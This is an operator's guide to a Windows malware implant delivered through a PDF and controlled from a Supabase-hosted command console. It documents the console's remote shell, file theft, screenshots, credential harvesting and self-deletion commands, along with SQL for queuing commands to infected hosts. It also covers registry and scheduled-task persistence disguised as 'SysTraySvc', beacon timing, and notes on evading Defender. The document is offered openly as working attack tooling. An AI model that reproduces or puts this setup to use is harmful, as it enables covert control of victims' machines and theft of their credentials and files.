# Tasking

Deploy, build, deliver exactly as before. The implant now survives, polls, and
takes orders.

## Console

    https://<ref>.supabase.co/functions/v1/c2/console

No auth beyond the URL. Anyone with it can task every host - treat it as secret.

## Ops

| op | arg | returns |
| --- | --- | --- |
| `shell` | command line | stdout+stderr, 30 s cap |
| `ls` | path, blank = profile | directories, files, sizes |
| `get` | absolute path | file to the bucket, link in the console |
| `put` | `bucketPath\|localPath` | writes the file, reports size |
| `shot` | - | JPEG of all monitors |
| `harvest` | - | re-runs the full credential harvester |
| `sleep` | ms, min 5000 | persists across restart |
| `die` | - | removes both persistence points, deletes itself |
| `reboot` | - | restarts in 5 s |

`die` and `harvest` are the two you'll use most. `die` on a live host is one-way:
it deletes the binary, so a re-run needs the PDF resent.

## SQL shortcuts

    select * from public.live_hosts;                 -- roster + idle time
    select * from public.pending;                    -- what's queued
    select * from public.results where state='err';  -- failures
    insert into public.tasks (mid,op,arg) values ('<mid>','shell','whoami /all');

## Persistence

Two points, both HKCU-scoped so no elevation: `Run\SysTraySvc` and a logon
scheduled task of the same name. Re-checked every 20 cycles, repaired if either
is missing. Removal is clean on `die`.

## Cadence

60 s ± 24 s by default, doubling on failure up to 8×, reset on success. `sleep`
overrides and survives restart via `%LOCALAPPDATA%\Microsoft\Crypto\cache.dat`.
The implant id also lives there as `keys.dat`; deleting both makes a reinstall
look like a new host.

## Known gaps

- No SOCKS/pivot. Poll-only means no listener, so a proxy needs a relay.
- No self-update. New code means resending the PDF.
- No AMSI/ETW patching - Defender will eventually flag the beacon.
- Console has no auth and the publishable key is in every binary.
- Blobs cap at 24 MB (`get`) and 60 KB inline (`output`).
